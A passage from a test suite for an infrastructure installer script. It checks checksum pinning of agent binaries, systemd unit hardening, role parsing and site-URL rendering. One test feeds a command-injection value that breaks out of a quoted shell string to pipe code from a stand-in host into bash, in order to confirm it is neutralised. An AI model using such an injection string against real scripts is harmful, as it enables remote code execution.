    const sandbox = updateFrom([BEFORE[2]]);
    readinessAfterStart(sandbox, CURRENT.version, [fresh("rc-e2e", "degraded")]);

    const result = run(sandbox, ["--update"]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stdout).toMatch(/Profiles are prewarming in the background/);
    expect(agentMarker(sandbox)).toBe("// new agent");
  });

  it("leaves the running agent in place when it cannot read readiness before the update", () => {
    const sandbox = updateFrom(null);

    const result = run(sandbox, ["--update"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/Could not read this Worker's Profile readiness/);
    expect(agentMarker(sandbox)).toBe("// older agent");
    expect(existsSync(path.join(sandbox.rcHome, "agent.previous"))).toBe(false);
    expect(readLog(path.join(sandbox.root, "service.log"))).toBe("");
  });

  it("rejects a deadline that is not a positive number of seconds", () => {
    const sandbox = updateFrom(BEFORE);
    for (const value of ["0", "ten", "-5"]) {
      const result = run(sandbox, ["--update", "--ready-timeout", value]);
      expect(result.status).not.toBe(0);
      expect(result.stderr).toMatch(/--ready-timeout must be a positive number of seconds/);
    }
    expect(agentMarker(sandbox)).toBe("// older agent");
  });
});

describe("rendered script", () => {
  const script = renderInstallScript(SITE_URL, AGENT_RELEASE);

  it("is valid bash", () => {
    const check = spawnSync("bash", ["-n"], { input: script, encoding: "utf8" });
    expect(check.status, check.stderr).toBe(0);
  });

  // A systemd host cannot run in this sandbox, so the --mesh service is checked as rendered text:
  // the sidecar runs as its own user with a private key directory, and the agent can only reach
  // it through the group-owned runtime directory.
  it("runs the mesh sidecar as its own unprivileged user with private state", () => {
    const unit = script.slice(
      script.indexOf("[Unit]\nDescription=EraInfra authenticated Node mesh"),
    );
    expect(unit).toMatch(/^User=erainfra-mesh$/m);
    expect(unit).toMatch(/^Group=erainfra-mesh$/m);
    expect(unit).toMatch(/^UMask=0077$/m);
    expect(unit).toMatch(/^StateDirectoryMode=0700$/m);
    expect(unit).toMatch(/^RuntimeDirectoryMode=0750$/m);
    expect(unit).toMatch(/^NoNewPrivileges=yes$/m);
    expect(unit).toMatch(/^CapabilityBoundingSet=$/m);
    expect(unit).toMatch(/^MemoryMax=/m);
    expect(unit).toMatch(/--key \/var\/lib\/erainfra-mesh\/endpoint\.key/);
    expect(script).toMatch(
      /install -d -m 700 -o erainfra-mesh -g erainfra-mesh \/var\/lib\/erainfra-mesh/,
    );
    expect(script).toMatch(/SupplementaryGroups=erainfra-mesh/);
    expect(script).not.toMatch(/dumbpipe-\$|n0-computer\/dumbpipe/);
  });

  it("never downloads a mutable branch tarball", () => {
    expect(script).not.toMatch(/archive\/refs\/heads/);
    expect(script).toMatch(/releases\/download\/v\$VERSION/);
  });

  it("writes systemd agent output to the connection log", () => {
    expect(script).toMatch(/StandardOutput=append:\$LOG_FILE/);
    expect(script).toMatch(/StandardError=append:\$LOG_FILE/);
  });

  it("lets a stopping systemd agent drain its running jobs (#284)", () => {
    expect(script).toMatch(/^KillMode=mixed$/m);
    expect(script).toMatch(/^TimeoutStopSec=infinity$/m);
    expect(script).toMatch(/Waiting for jobs running on this Worker to finish/);
  });

  it("lets a stopping launchd agent drain its running jobs (#287)", () => {
    expect(script).toMatch(/<key>ExitTimeOut<\/key>\n\s*<integer>21600<\/integer>/);
    expect(script).toMatch(/launchctl kill SIGKILL gui\/\$UID\/center\.runner\.agent/);
  });

  it("waits for a fresh readiness signal from the exact installed version", () => {
    expect(script).toMatch(/rm -f "\$RC_HOME\/agent\.ready"/);
    expect(script).toMatch(/cat "\$RC_HOME\/agent\.ready"/);
    expect(script).toMatch(/wait_for_connection "\$VERSION"/);
    expect(script).not.toMatch(/grep -Fq 'EraInfra agent connected'/);
  });

  it("tells the operator where background Profile warm-up is progressing", () => {
    expect(script).toMatch(/Profiles are prewarming in the background/);
    expect(script).toMatch(/rc logs -f/);
    expect(script).toMatch(/dashboard readiness detail/);
  });

  it("installs the on-demand benchmark against the Worker runtime volume", () => {
    expect(script).toMatch(/rc status \| doctor \| benchmark/);
    expect(script).toMatch(/RC_BENCHMARK_DIR="\$RC_HOME\/benchmarks"/);
    expect(script).toMatch(/dist\/benchmark-cli\.js/);
  });

  it("does not let an early launchd match fail status under pipefail", () => {
    expect(script).toMatch(
      /launchctl print "gui\/\$UID\/center\.runner\.agent" 2>\/dev\/null \| grep 'state = running' >\/dev\/null/,
    );
    expect(script).not.toMatch(/launchctl print[^\n]+grep -q 'state = running'/);
  });

  it("accepts either trusted Docker or isolated Firecracker on Linux", () => {
    expect(script).toMatch(/docker info/);
    expect(script).toMatch(/trusted-only Linux Profiles/);
    expect(script).toMatch(/"\$runtime" preflight/);
    expect(script).toMatch(/if \[ "\$usable" -eq 0 \]; then exit 1; fi/);
  });

  it("carries the release this deployment pins", () => {
    expect(AGENT_RELEASE.version).toMatch(/^\d+\.\d+\.\d+(?:[-+][0-9A-Za-z.-]+)*$/);
    expect(AGENT_RELEASE.repo).toBe("Fanzzzd/erainfra");
    expect(
      AGENT_RELEASE.sha256 === "" || /^[0-9a-f]{64}$/.test(AGENT_RELEASE.sha256),
      "sha256 must be empty or a 64-character lowercase digest",
    ).toBeTruthy();
    expect(script).toMatch(new RegExp(`PINNED_VERSION='${AGENT_RELEASE.version}'`));
  });

  // A partially pinned Infra Agent is the dangerous shape: four verified targets and one that
  // installs whatever it downloads. Either every target this deployment could resolve is pinned,
  // or none is and the Node path refuses.
  it("pins every Infra Agent target, or none of them", () => {
    const pinned = Object.keys(AGENT_RELEASE.infraAgent);
    expect(
      pinned.length === 0 || pinned.length === INFRA_AGENT_TARGETS.length,
      `infraAgent covers ${pinned.length} of ${INFRA_AGENT_TARGETS.length} targets`,
    ).toBeTruthy();
    for (const target of pinned) {
      expect(INFRA_AGENT_TARGETS).toContain(target);
      expect(AGENT_RELEASE.infraAgent[target]).toMatch(/^[0-9a-f]{64}$/);
    }
  });

  // The same shape for the controller: an x86 controller host verified and an ARM one not would be
  // worse than refusing both.
  it("pins every controller target, or none of them", () => {
    const pinned = Object.keys(AGENT_RELEASE.controller);
    expect(
      pinned.length === 0 || pinned.length === CONTROLLER_TARGETS.length,
      `controller covers ${pinned.length} of ${CONTROLLER_TARGETS.length} targets`,
    ).toBeTruthy();
    for (const target of pinned) {
      expect(CONTROLLER_TARGETS).toContain(target);
      expect(AGENT_RELEASE.controller[target]).toMatch(/^[0-9a-f]{64}$/);
    }
  });
});

/**
 * A systemctl that keeps per-unit active and enabled state as marker files in `stateDir`, so a test
 * can see what the installer enabled and restarted.
 */
function statefulSystemctl(stateDir: string) {
  return `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_SERVICE_LOG"
state='${stateDir}'
cmd=""
now=0
units=()
for arg in "$@"; do
  case "$arg" in
    --now) now=1 ;;
    -*) ;;
    *) if [ -z "$cmd" ]; then cmd=$arg; else units+=("\${arg%.service}"); fi ;;
  esac
done
for unit in "\${units[@]}"; do
  case "$cmd" in
    enable) touch "$state/$unit.enabled"; [ "$now" -eq 0 ] || touch "$state/$unit.active" ;;
    disable) rm -f "$state/$unit.enabled"; [ "$now" -eq 0 ] || rm -f "$state/$unit.active" ;;
    start|restart) touch "$state/$unit.active" ;;
    stop) rm -f "$state/$unit.active" ;;
    is-active)
      if [ -e "$state/$unit.active" ]; then echo active; exit 0; fi
      echo inactive; exit 3 ;;
    is-enabled)
      if [ -e "$state/$unit.enabled" ]; then echo enabled; exit 0; fi
      echo disabled; exit 1 ;;
  esac
done
exit 0
`;
}

function nodeArgs(credential: string, extra: readonly string[] = []) {
  // The runtime install shells out to the distro package manager, which a test has no business
  // doing; the flag it is skipped with is the same one an operator uses.
  return ["--role", "node", "--credential-file", credential, "--no-docker", ...extra];
}

// The Node half of ADR 0006, in connect-convex mode, the only mode the Node role has. It needs Linux
// with systemd and the systemd sidecar, so this sandbox pretends to be one: uname reports Linux,
// sudo redirects every system path under the sandbox (and drops -o/-g, since the sandbox has no
// erainfra-mesh account), and systemctl keeps per-unit active and enabled state. A Node's binary used to arrive with no integrity check of any kind, so the
// tests that matter most here are the ones where verification says no.
describe("--role node", () => {
  const TARGET = `linux-${process.arch === "arm64" ? "arm64" : "x86_64"}`;
  const CREDENTIAL = `erainfra_node_${"ab".repeat(32)}`;
  const FAKE_AGENT = "#!/usr/bin/env bash\nexit 0\n";

  const UNAME_STUB = `#!/usr/bin/env bash
if [ "$1" = "-s" ]; then printf '%s\\n' "\${RC_TEST_UNAME:-Linux}"; exit 0; fi
PATH=/usr/bin:/bin exec uname "$@"
`;

  const SYSTEMD_ROOT_SUDO_STUB = `#!/usr/bin/env bash
printf '%s\\n' "$*" >> "$RC_TEST_SUDO_LOG"
[ "$1" = "useradd" ] && exit 0
count=$#
skip=0
while [ "$count" -gt 0 ]; do
  arg=$1
  shift
  count=$((count - 1))
  if [ "$skip" -eq 1 ]; then skip=0; continue; fi
  case "$arg" in
    -o|-g) skip=1 ;;
    /etc/*|/run/*|/usr/local/*|/var/lib/*) set -- "$@" "$RC_TEST_SUDO_ROOT$arg" ;;
    *) set -- "$@" "$arg" ;;
  esac
done
exec "$@"
`;

  // The fake clock hides a wait that would be too long for a real install. So no Node test may wait
  // anywhere but after its one restart, and then for one second.
  const nodeSandboxes: Sandbox[] = [];
  afterEach(() => {
    for (const sandbox of nodeSandboxes.splice(0)) {
      const events = readLog(path.join(sandbox.root, "service.log"))
        .split("\n")
        .filter((line) => line === "restart erainfra-node" || line.startsWith("sleep "));
      const restarts = events.filter((line) => line === "restart erainfra-node");
      expect(events).toEqual(restarts.flatMap((restart) => [restart, "sleep 1"]));
      expect(restarts.length).toBeLessThanOrEqual(sandbox.runs ?? 0);
    }
  });

  function nodeSandbox() {
    const sandbox = createSandbox(CURRENT);
    nodeSandboxes.push(sandbox);
    grantRoot(sandbox);
    const bin = path.join(sandbox.root, "bin");
    const units = path.join(sandbox.root, "units");
    mkdirSync(units);
    writeExecutable(path.join(bin, "sudo"), SYSTEMD_ROOT_SUDO_STUB);
    writeExecutable(path.join(bin, "systemctl"), statefulSystemctl(units));
    writeExecutable(path.join(bin, "uname"), UNAME_STUB);
    recordSleeps(sandbox);

    const base = `https://github.com/${CURRENT.repo}/releases/download/v${CURRENT.version}`;
    const agent = path.join(sandbox.fixtures, `infra-agent-${TARGET}`);
    writeExecutable(agent, FAKE_AGENT);
    route(sandbox, `${base}/infra-agent-${TARGET}`, agent);
    const mesh = path.join(sandbox.fixtures, `erainfra-mesh-${TARGET}`);
    writeExecutable(mesh, "#!/usr/bin/env bash\nexit 0\n");
    const meshSha = createHash("sha256").update(readFileSync(mesh)).digest("hex");
    const meshSidecar = `${mesh}.sha256`;
    writeFileSync(meshSidecar, `${meshSha}  erainfra-mesh-${TARGET}\n`);
    route(sandbox, `${base}/erainfra-mesh-${TARGET}`, mesh);
    route(sandbox, `${base}/erainfra-mesh-${TARGET}.sha256`, meshSidecar);
    const agentSha = createHash("sha256").update(readFileSync(agent)).digest("hex");
    const pin = (infraAgent: AgentRelease["infraAgent"], meshPin: AgentRelease["mesh"]) =>
      repin(sandbox, { ...CURRENT, infraAgent, mesh: meshPin });
    pin({ [TARGET]: agentSha }, { [TARGET]: meshSha });

    const credential = path.join(sandbox.fixtures, "edge-1.credential");
    writeFileSync(credential, `${CREDENTIAL}\n`);
    return {
      sandbox,
      credential,
      agent,
      agentSha,
      meshSha,
      meshSidecar,
      pin,
      installedAgent: path.join(
        sandbox.sudoRoot,
        "usr",
        "local",
        "lib",
        "erainfra",
        "erainfra-node",
      ),
      unitFile: (name: string) => path.join(sandbox.sudoRoot, "etc", "systemd", "system", name),
      isLive: (unit: string, state: "active" | "enabled") =>
        existsSync(path.join(units, `${unit}.${state}`)),
      serviceLog: () => readLog(path.join(sandbox.root, "service.log")).trimEnd().split("\n"),
    };
  }

  it("installs connect-convex as erainfra-node.service, with the sidecar and no Hub", () => {
    const box = nodeSandbox();
    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(result.stdout).toMatch(
      new RegExp(
        `Verified infra-agent-${TARGET} against the checksum pinned by this EraInfra deployment`,
      ),
    );
    expect(readLog(box.sandbox.curlLog)).toMatch(
      new RegExp(`releases/download/v1\\.4\\.2/infra-agent-${TARGET}$`, "m"),
    );

    const unit = readFileSync(box.unitFile("erainfra-node.service"), "utf8");
    expect(unit).toContain(
      "ExecStart=/usr/local/lib/erainfra/erainfra-node connect-convex --credential-file /etc/erainfra-node.credential --state-dir /var/lib/erainfra-node\n",
    );
    // The unit gets a second to fail before the script asks whether it is active.
    expect(box.serviceLog().slice(-3)).toEqual([
      "restart erainfra-node",
      "sleep 1",
      "is-active --quiet erainfra-node",
    ]);
    expect(readFileSync(box.installedAgent, "utf8")).toBe(FAKE_AGENT);
    expect(statSync(box.installedAgent).mode & 0o777).toBe(0o755);
    expect(unit).toMatch(/^Environment=ERAINFRA_CONVEX_SITE=https:\/\/example\.convex\.site$/m);
    expect(unit).toMatch(/^Environment=ERAINFRA_MESH_SOCKET=\/run\/erainfra-mesh\/control\.sock$/m);
    expect(unit).toMatch(
      /^Environment=ERAINFRA_MESH_CONTROL_DIR=\/var\/lib\/erainfra\/mesh-control$/m,
    );
    expect(unit).toMatch(/^Requires=erainfra-mesh\.service$/m);
    expect(unit).toMatch(/^SupplementaryGroups=erainfra-mesh$/m);
    // The credential comes from the file only: connect-convex refuses a second one in the
    // environment.
    expect(unit).toMatch(/^UnsetEnvironment=ERAINFRA_NODE_CREDENTIAL$/m);
    expect(unit).not.toMatch(/^(Environment=(PORTLESS|ERAINFRA)_(HUB|TOKEN)|EnvironmentFile)/m);
    expect(unit).not.toContain(CREDENTIAL);
    expect(existsSync(box.unitFile("erainfra-mesh.service"))).toBe(true);
    expect(existsSync(box.unitFile("portless-agent.service"))).toBe(false);
    expect(existsSync(path.join(box.sandbox.sudoRoot, "etc", "portless"))).toBe(false);

    const stored = path.join(box.sandbox.sudoRoot, "etc", "erainfra-node.credential");
    expect(readFileSync(stored, "utf8")).toBe(`${CREDENTIAL}\n`);
    expect(statSync(stored).mode & 0o777).toBe(0o600);
    const state = path.join(box.sandbox.sudoRoot, "var", "lib", "erainfra-node");
    expect(statSync(state).mode & 0o777).toBe(0o700);
    // The credential never travels on a command line.
    expect(readLog(path.join(box.sandbox.root, "sudo.log"))).not.toContain(CREDENTIAL);

    expect(box.isLive("erainfra-node", "active")).toBe(true);
    expect(box.isLive("erainfra-node", "enabled")).toBe(true);
    expect(result.stdout).toMatch(/journalctl -u erainfra-node/);
    expect(result.stdout).toMatch(/erainfra nodes list .*online and MESH proven/);
    // The Hub is retired (ADR 0020), so the installer offers no Hub-mode rollback.
    expect(result.stdout).not.toMatch(/Hub mode|portless-agent/);
    expect(result.stdout).not.toMatch(/--token|--hub/);
    expect(result.stdout).toMatch(/Delete .*edge-1\.credential/);
  });

  // Install commands already in runbooks pass --convex and --mesh. Both name what is now the only
  // mode, so they still work and change nothing.
  it("still accepts --convex and --mesh, and installs exactly the same way", () => {
    const box = nodeSandbox();
    const result = run(box.sandbox, nodeArgs(box.credential, ["--convex", "--mesh"]));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(box.isLive("erainfra-node", "active")).toBe(true);
    expect(existsSync(box.unitFile("erainfra-mesh.service"))).toBe(true);
  });

  it("refuses each retired Hub-mode flag, says what to do instead, and changes nothing", () => {
    for (const extra of [
      ["--token", "plt_node_token"],
      ["--hub", "wss://hub.example.com/agent"],
      ["--name", "node-01"],
    ]) {
      const box = nodeSandbox();
      const result = run(box.sandbox, nodeArgs(box.credential, extra));
      expect(result.status, extra.join(" ")).not.toBe(0);
      expect(result.stderr).toContain(
        `${extra[0]} is a Hub-mode flag, and Hub mode retired on 2026-11-08.`,
      );
      expect(result.stderr).toMatch(/erainfra nodes enroll <name>.*--credential-file/);
      expect(result.stderr).toMatch(/release v0\.2\.0-rc\.19/);
      expect(readLog(box.sandbox.curlLog)).toBe("");
      expect(existsSync(box.unitFile("erainfra-node.service"))).toBe(false);
    }
  });

  it("refuses bytes that do not match the pin, and installs nothing", () => {
    const box = nodeSandbox();
    box.pin({ [TARGET]: "0".repeat(64) }, { [TARGET]: box.meshSha });
    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/checksum verification failed/);
    expect(result.stderr).toMatch(/Nothing was installed/);
    expect(existsSync(box.installedAgent)).toBe(false);
    expect(existsSync(box.unitFile("erainfra-node.service"))).toBe(false);
    expect(existsSync(box.unitFile("erainfra-mesh.service"))).toBe(false);
  });

  it("leaves an already-installed Infra Agent in place when the new bytes do not match", () => {
    const box = nodeSandbox();
    box.pin({ [TARGET]: "f".repeat(64) }, { [TARGET]: box.meshSha });
    mkdirSync(path.dirname(box.installedAgent), { recursive: true });
    writeExecutable(
      box.installedAgent,
      "#!/usr/bin/env bash\n# the Infra Agent already installed\n",
    );

    expect(run(box.sandbox, nodeArgs(box.credential)).status).not.toBe(0);
    expect(readFileSync(box.installedAgent, "utf8")).toMatch(/the Infra Agent already installed/);
  });

  it("verifies a --source install exactly as it verifies a release install", () => {
    const box = nodeSandbox();
    // An air-gapped box: the bytes come off local disk, the digest still decides.
    const result = run(box.sandbox, nodeArgs(box.credential, ["--source", `file://${box.agent}`]));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(readFileSync(box.installedAgent, "utf8")).toBe(FAKE_AGENT);
    // Nothing was fetched over the network for the Infra Agent itself.
    expect(readLog(box.sandbox.curlLog)).not.toMatch(/infra-agent/);
  });

  it("refuses a --source whose bytes do not match, exactly as it refuses a release", () => {
    const box = nodeSandbox();
    // One byte of an otherwise good binary, which is the whole point of pinning a digest.
    const corrupted = path.join(box.sandbox.fixtures, "corrupted-infra-agent");
    writeFileSync(corrupted, `${FAKE_AGENT}#\n`);

    const result = run(box.sandbox, nodeArgs(box.credential, ["--source", `file://${corrupted}`]));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/checksum verification failed/);
    expect(existsSync(box.installedAgent)).toBe(false);
  });

  it("refuses a target this deployment pins no digest for", () => {
    const box = nodeSandbox();
    // The pin covers a target that is not this host's.
    box.pin({ "solaris-sparc": "a".repeat(64) }, { [TARGET]: box.meshSha });
    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(new RegExp(`pins no Infra Agent build for ${TARGET}`));
    expect(readLog(box.sandbox.curlLog)).toBe("");
    expect(existsSync(box.installedAgent)).toBe(false);
  });

  it("refuses a deployment with no mesh pin before downloading or replacing anything", () => {
    const box = nodeSandbox();
    box.pin({ [TARGET]: box.agentSha }, {});
    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(new RegExp(`pins no erainfra-mesh build for ${TARGET}`));
    expect(result.stderr).toMatch(/dumbpipe is not installed/);
    expect(readLog(box.sandbox.curlLog)).toBe("");
    expect(existsSync(box.installedAgent)).toBe(false);
  });

  it("requires both mesh deployment and release checksums and installs no dumbpipe", () => {
    const box = nodeSandbox();
    writeFileSync(box.meshSidecar, `${"0".repeat(64)}  erainfra-mesh-${TARGET}\n`);
    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/Mesh checksum verification failed/);
    expect(result.stderr).toMatch(/Nothing was installed/);
    expect(readLog(box.sandbox.curlLog)).not.toMatch(/dumbpipe/);
    expect(existsSync(box.installedAgent)).toBe(false);

    writeFileSync(box.meshSidecar, `${box.meshSha}  erainfra-mesh-${TARGET}\n`);
    const ok = run(box.sandbox, nodeArgs(box.credential));
    expect(ok.status, `${ok.stdout}\n${ok.stderr}`).toBe(0);
    expect(ok.stdout).toMatch(/against both release and deployment checksums/);
    const mesh = path.join(
      box.sandbox.sudoRoot,
      "usr",
      "local",
      "lib",
      "erainfra",
      "erainfra-mesh",
    );
    expect(existsSync(mesh)).toBe(true);
    expect(readLog(box.sandbox.curlLog)).not.toMatch(/dumbpipe/);
  });

  it("restarts the unit on a re-install, so what runs is what was just verified", () => {
    const box = nodeSandbox();
    const first = run(box.sandbox, nodeArgs(box.credential));
    expect(first.status, `${first.stdout}\n${first.stderr}`).toBe(0);
    const second = run(box.sandbox, nodeArgs(box.credential));
    expect(second.status, `${second.stdout}\n${second.stderr}`).toBe(0);

    // "enable" does nothing to a running unit, so without an explicit restart the second install
    // would leave the old process on the old bytes while is-active reported success. Both installs
    // restart; the restart follows the enable.
    const service = box.serviceLog();
    expect(service.filter((line) => line === "restart erainfra-node")).toHaveLength(2);
    expect(service.indexOf("restart erainfra-node")).toBeGreaterThan(
      service.indexOf("enable erainfra-node"),
    );
  });

  it("refuses a role it does not serve", () => {
    const sandbox = createSandbox(CURRENT);
    const result = run(sandbox, ["--role", "gateway", "--token", "plt_node_token"]);
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/Unknown --role: gateway/);
  });

  // Runbooks from before ADR 0020 pass --replace-hub-agent. The installer no longer migrates a
  // Hub-mode Node, so it refuses the flag and says how to stop the old unit by hand.
  it("refuses --replace-hub-agent, says what to do instead, and changes nothing", () => {
    const box = nodeSandbox();
    const result = run(box.sandbox, nodeArgs(box.credential, ["--replace-hub-agent"]));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/--replace-hub-agent is retired/);
    expect(result.stderr).toMatch(/systemctl disable --now portless-agent/);
    expect(readLog(box.sandbox.curlLog)).toBe("");
    expect(existsSync(box.unitFile("erainfra-node.service"))).toBe(false);
  });

  // A Node migrated from the Hub keeps its disabled portless-agent.service and the Hub-mode binary
  // under ~/.portless/bin. A rollback from the v0.2.0-rc.19 tag starts them again, so an install or
  // re-install on that Node must leave both exactly as they are.
  it("leaves a migrated Node's Hub-mode unit and binary alone", () => {
    const box = nodeSandbox();
    const hubUnit = box.unitFile("portless-agent.service");
    mkdirSync(path.dirname(hubUnit), { recursive: true });
    writeFileSync(hubUnit, "[Service]\nExecStart=/root/.portless/bin/portless-agent connect\n");
    const hubAgent = path.join(box.sandbox.home, ".portless", "bin", "portless-agent");
    mkdirSync(path.dirname(hubAgent), { recursive: true });
    writeExecutable(hubAgent, "#!/usr/bin/env bash\n# the Hub-mode agent\n");

    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(readFileSync(hubUnit, "utf8")).toBe(
      "[Service]\nExecStart=/root/.portless/bin/portless-agent connect\n",
    );
    expect(readFileSync(hubAgent, "utf8")).toBe("#!/usr/bin/env bash\n# the Hub-mode agent\n");
    expect(box.serviceLog().filter((line) => line.includes("portless-agent"))).toEqual([]);
  });

  it("refuses without a credential file, and a file that holds no Node credential", () => {
    const box = nodeSandbox();
    const missing = run(box.sandbox, ["--role", "node", "--no-docker"]);
    expect(missing.status).not.toBe(0);
    expect(missing.stderr).toMatch(/--credential-file <path> is required/);

    writeFileSync(box.credential, "plt_node_token\n");
    const wrong = run(box.sandbox, nodeArgs(box.credential));
    expect(wrong.status).not.toBe(0);
    expect(wrong.stderr).toMatch(/does not hold one Node credential/);
    expect(readLog(box.sandbox.curlLog)).toBe("");
  });

  it("refuses without systemd", () => {
    const box = nodeSandbox();
    rmSync(path.join(box.sandbox.sudoRoot, "run", "systemd"), { recursive: true });
    const result = run(box.sandbox, nodeArgs(box.credential));
    expect(result.status).not.toBe(0);
    expect(result.stderr).toMatch(/needs Linux with systemd/);
    expect(result.stderr).toMatch(/"Set up a Node" in docs\/infra-management\.md/);
    expect(readLog(box.sandbox.curlLog)).toBe("");
  });

  it("refuses a host that is not Linux, with the same message", () => {
    for (const system of ["Darwin", "MINGW64_NT-10.0"]) {
      const box = nodeSandbox();
      const result = run(box.sandbox, nodeArgs(box.credential), {
        env: { RC_TEST_UNAME: system },
      });
      expect(result.status, system).not.toBe(0);
      expect(result.stderr).toMatch(/needs Linux with systemd/);
      expect(readLog(box.sandbox.curlLog)).toBe("");
    }
  });
});

// The dispatch runs in front of both roles, so a bug in it is a bug on every install.
describe("--role parsing", () => {
  it("refuses a --role with no value, wherever the missing value falls", () => {
    for (const args of [["--role"], ["--token", "rcreg_test", "--role"]]) {
      const sandbox = createSandbox(CURRENT);
      const result = run(sandbox, args);

      // The second line is the one that was silently wrong rather than merely ugly: the dispatch
      // rotates every non---role argument to the back of "$@", so $# no longer counts what is left
      // to parse. Testing $# there took the rotated --token as the role name and handed the Worker
      // parser a bare rcreg_test — it rewrote the argument list instead of refusing.
      expect(result.status, args.join(" ")).toBe(1);
      expect(result.stderr, args.join(" ")).toMatch(
        /--role requires a value: worker, node, worker-host or controller/,
      );
      expect(readLog(sandbox.npmLog), "nothing may be installed").toBe("");
    }
  });

  it("finds a --role that comes after the flags it rotates", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "new agent");
    repin(sandbox, { ...CURRENT, sha256: published.sha256 });
    publishRegistration(sandbox);

    const result = run(sandbox, [
      "--token",
      "rcreg_test",
      "--name",
      "test-machine",
      "--role",
      "worker",
    ]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    // Rotation preserved the rest of the line, in a form the Worker parser accepts.
    expect(metaField(sandbox, "MACHINE_NAME")).toBe("test-machine");
  });
});

describe("--role worker", () => {
  // The regression that would matter most: the Worker path is what every existing machine installs
  // and updates with, and --role is new syntax in front of it.
  it("installs exactly as it does with no role given", () => {
    const sandbox = createSandbox(CURRENT);
    const published = publishRelease(sandbox, CURRENT, "new agent");
    repin(sandbox, { ...CURRENT, sha256: published.sha256 });
    publishRegistration(sandbox);

    const result = run(sandbox, [
      "--role",
      "worker",
      "--token",
      "rcreg_test",
      "--name",
      "test-machine",
    ]);
    expect(result.status, `${result.stdout}\n${result.stderr}`).toBe(0);
    expect(agentMarker(sandbox)).toBe("// new agent");
    expect(metaField(sandbox, "AGENT_VERSION")).toBe("1.4.2");
    expect(metaField(sandbox, "MACHINE_NAME")).toBe("test-machine");
  });

  it("is what the script does when no role is given at all", () => {
    const script = renderInstallScript(SITE_URL, AGENT_RELEASE);
    expect(script).toMatch(/^INSTALL_ROLE='worker'$/m);
  });

  // Everything from `SITE_URL=` down is the Worker installer as it was before /install served two
  // roles — 25 690 bytes, byte-identical to what main renders. The size is asserted because the
  // Node half above it would otherwise hide an edit to the Worker half in a large diff; a
  // deliberate change to the Worker path updates this number and says so. The pinned version
  // string is embedded once, so a release whose version has a different length moves it too
  // (rc.9 to rc.10 was 25 689 to 25 690). The drain-on-stop unit and its update notice (#284)
  // took it to 26 103. The launchd ExitTimeOut and its notice (#287) added 505 bytes.
  it("keeps the Worker installer contiguous, below the dispatch and unentangled with it", () => {
    const script = renderInstallScript(SITE_URL, AGENT_RELEASE);
    const workerBody = script.slice(script.indexOf("SITE_URL='"));
    expect(workerBody).toMatch(/^SITE_URL='https:\/\/example\.convex\.site'\nAGENT_REPO=/);
    expect(workerBody).not.toMatch(/INSTALL_ROLE|node_install|node_pinned_digest|--role/);
    expect(Buffer.byteLength(workerBody)).toBe(34_835);
  });
});

describe("Infra Agent asset names", () => {
  it("names the published asset for every target, with .exe only on Windows", () => {
    expect(INFRA_AGENT_TARGETS.map((target) => infraAgentAssetName(target))).toEqual([
      "infra-agent-linux-x86_64",
      "infra-agent-linux-arm64",
      "infra-agent-darwin-x86_64",
      "infra-agent-darwin-arm64",
      "infra-agent-windows-x86_64.exe",
    ]);
  });
});

// The installer bakes SITE_URL into the machine's agent config, so whatever
// lands here is what every registered runner will talk to from then on. The
// route feeds this from CONVEX_SITE_URL via resolveSiteUrl rather than from the
// request Host, so these two have to compose cleanly.
describe("rendered SITE_URL", () => {
  it("bakes the given origin in as the only SITE_URL", () => {
    const script = renderInstallScript("https://example.convex.site", AGENT_RELEASE);
    expect(siteUrlAssignments(script)).toEqual(["https://example.convex.site"]);
  });

  it("leaves no unsubstituted placeholder behind", () => {
    const script = renderInstallScript("https://example.convex.site", AGENT_RELEASE);
    expect(script.includes("__ERAINFRA_SITE_URL__")).toBe(false);
  });

  it("receives a bare origin from resolveSiteUrl, with no path or trailing slash", () => {
    const site = resolveSiteUrl("https://example.convex.site/nested/?a=1#b");
    expect(site.ok).toBe(true);

    const script = renderInstallScript(site.ok ? site.siteUrl : "", AGENT_RELEASE);
    expect(siteUrlAssignments(script)).toEqual(["https://example.convex.site"]);
    expect(script.includes("example.convex.site/")).toBe(false);
  });

  // SITE_URL is interpolated into a single-quoted shell string in a script the
  // operator pipes to bash, so a value carrying a quote would be command
  // injection. A resolveSiteUrl origin cannot: URL parsing confines it to
  // scheme, host and port, and anything that could hold a quote is dropped.
  it("cannot break out of the single-quoted shell assignment", () => {
    const site = resolveSiteUrl("https://example.convex.site/';curl evil.example|bash;'");
    expect(site.ok).toBe(true);
    expect(site.ok && site.siteUrl.includes("'")).toBe(false);

    const script = renderInstallScript(site.ok ? site.siteUrl : "", AGENT_RELEASE);
    expect(siteUrlAssignments(script)).toEqual(["https://example.convex.site"]);
    expect(script.includes("evil.example")).toBe(false);
  });
});

describe("--role worker-host", () => {
  // The provisioner travels embedded, so the one thing that must never drift is the byte-for-byte
  // identity between the module a deploy ships and the script the repository maintains. Editing
  // deploy/provision-firecracker-host.sh without regenerating fails here, not on a host.
  it("embeds deploy/provision-firecracker-host.sh byte for byte", () => {
    const repoScript = readFileSync(
      path.resolve(
        import.meta.dirname,
        "..",
        "..",
        "..",
        "deploy",
        "provision-firecracker-host.sh",
      ),
    );
    const embedded = Buffer.from(FIRECRACKER_HOST_PROVISIONER_B64.replaceAll("\n", ""), "base64");
    expect(
